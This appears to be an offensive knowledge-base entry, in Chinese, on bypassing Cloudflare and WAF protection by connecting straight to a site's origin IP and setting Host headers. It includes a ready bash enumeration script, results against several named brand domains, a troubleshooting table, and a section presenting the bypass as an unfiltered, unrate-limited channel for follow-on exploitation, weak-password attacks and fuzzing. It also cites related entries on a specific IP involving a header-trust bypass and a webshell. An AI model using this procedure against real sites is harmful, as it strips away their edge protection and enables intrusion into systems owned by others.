# 源站单 IP 多品牌 vhost 按 Host 头直出 → 整段绕过 CDN/CF/WAF

## 0. 适用面与结论
- 单一源站 IP 的 **80/tcp** 公网可直连，nginx 按 `Host` 头分发多个品牌 vhost；
  未知 Host 落到默认 server（`Welcome to nginx!` 一类），说明没有任何回源白名单 / 边缘校验。
- 这些品牌中一部分的公网 DNS 指向 Cloudflare（`104.20.x` / `172.66-67.x`），
  但同一内容可经"源站 IP + Host 头"零认证取到，且响应**无 `cf-ray` / `cf-cache-status`**。
- 另一部分品牌的 DNS 干脆直接解析到源站 IP —— 连"绕过"都不需要，本就无边缘。
- 源站 nginx 配置里可能已定义 `limit_req_zone` 但**未被任何 location 引用**（限速写了没启用），
  因此这条通路上也不存在速率限制。
- 结论：边缘的 WAF / Bot 管理 / 速率限制 / 地理拦截对该入口整体失效；
  该 IP 上的所有品牌站共享同一绕过面。

## 1. 前置
- 已获得候选源站 IP（证书 SAN/CT 反查、DNS 历史、前端 bundle 里的兄弟域名、同 IP 站群、`pma-*` 之类的运维/托管子域）。
- 候选品牌域名清单（可从证书 SAN、CF 后各子域的页面引用、同主体其他 TLD 收集）。
- 执行机有系统/TUN/记录代理时**必须** `curl --noproxy '*'`；否则请求回 CDN 边缘，永远只看到 403 假阴性。
- 优先打 **:80**：`:443` 常被统一 301 回主站或证书不匹配，绕过面往往只在 80。

## 2. 枚举脚本

```bash
#!/usr/bin/env bash
# 源站多品牌 vhost 矩阵枚举：Host 头直连绕 CDN
# 用法: bash origin_vhost_matrix_enum.sh <ORIGIN_IP> hosts.txt   （hosts.txt 每行一个域名）
IP="${1:?usage: $0 <ORIGIN_IP> <hosts.txt>}"
HOSTS_FILE="${2:?hosts file}"
CURL="curl --noproxy '*' -sS -m 15"

echo "== 0) 默认 server 基线（未知 Host）=="
$CURL -o /dev/null -w 'nosuch   %{http_code} %{size_download}B\n' \
      -H 'Host: zz-nosuch-vhost.invalid' "http://$IP/"

echo "== 1) 逐 vhost 探测（带 XFP 免 301；判据看 200 + title + 无 cf-ray）=="
while read -r h; do
  [ -z "$h" ] && continue
  printf '%-40s ' "$h"
  $CURL -o /tmp/vh.html -D /tmp/vh.hdr -w '%{http_code} %{size_download}B ' \
        -H "Host: $h" -H 'X-Forwarded-Proto: https' "http://$IP/"
  grep -oiE '<title>[^<]*' /tmp/vh.html | head -1 | sed 's/<title>//I' | tr -d '\r' | tr '\n' ' '
  printf ' cf-ray=%s\n' "$(grep -i '^cf-ray:' /tmp/vh.hdr | tr -d '\r' | cut -d' ' -f2)"
done < "$HOSTS_FILE"

echo "== 2) DNS 对照：公网在 CF 段 / 直接指源站 =="
while read -r h; do
  [ -z "$h" ] && continue
  printf '%-40s ' "$h"; dig +short "$h" | tr '\n' ' '; echo
done < "$HOSTS_FILE"
```

## 3. 实测结果样例（同一 IP、同一批命令）
| Host | 结果 | 备注 |
|---|---|---|
| `zz-nosuch-vhost.invalid` | 200 / 615B "Welcome to nginx!" | 默认 server 基线 |
| `ieo.<主域>` | 200 / 4021B，title=Apply for IEO | 公网 DNS 在 CF 段 |
| `launchpad.<主域>` | 200 / 59202B | 同上 |
| `listing.<主域>` | 200 / 126128B | 同上 |
| `secretroom.<主域>` | 200 / 2751B | 同上 |
| `referral.<主域>` | 200，正常业务页 | 同上 |
| `partida.io` / `test.partida.io` | 200 / 16009B | 兄弟品牌 |
| `pma-hosting.partida.io` | 401 / 574B | **DNS 直接解析到源站 IP** |
| `smart-listing.io` | 200 / 552800B | 兄弟品牌 |
| `today-news.com` | 200 / 71064B（`/wp-login.php` 200） | WordPress 站 |

所有响应均 `Server: nginx`、**无 `cf-ray`**。

## 4. 判据（三步，缺一不成立）
1. **未知 Host 有默认页** ⇒ 源站按 Host 分发且不拉黑未知 Host（具备绕过前提）。
2. **Host 命中即 200 + 该品牌 title + 无 cf-ray** ⇒ 确实打到源站而非边缘。
3. **同域名的公网 DNS 在 CDN 段（或直接指源站）** ⇒ 构成边缘防护绕过，而不是单站本就没上 CDN。
   多个品牌一致 ⇒ 整段绕过。

## 5. 常见假阴性 / 失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + Cloudflare 页 | 走了系统/记录代理 | `--noproxy '*'`，直接对 IP 发 |
| 301 → `https://<域名>/…` | 未带 `X-Forwarded-Proto: https` | 两个头一起带 |
| 200 但不是目标站 | Host 写错，命中默认或别家 vhost | 用规范域名，逐个比对 title/体积 |
| 连 `:443` 全 301 | 源站 443 统一跳主站/证书不匹配 | 只在 `:80` 上做 |
| 之前通、现在 403/RST | 源站已加回源白名单或换 IP | 重新定位源站；或改从 CF 通路复核 |

## 6. 价值
- 快速铺开资产归属：一台源站 IP 上挂着多个品牌/子品牌，攻击面一次性放大。
- 提供**无 WAF/无限速**的投递通道，可承载后续未认证漏洞利用（config/CVE 链、后台弱口令、参数 fuzz），
  不受 BCyber/CF 拦截。
- 同族条目：该 IP 上的博客 WordPress 路径与 XFP 盲信（`kb:p2pb2b-blog-origin-49.12.4.167-xfp-trust-bypass-cloudflare-b`，id 30821）、
  同 IP 遗留 vhost 的 WebShell 命中（`kb:p2pb2b-testnews-vhost-host-header-thirdparty-webshell-t35548`，id 30832）。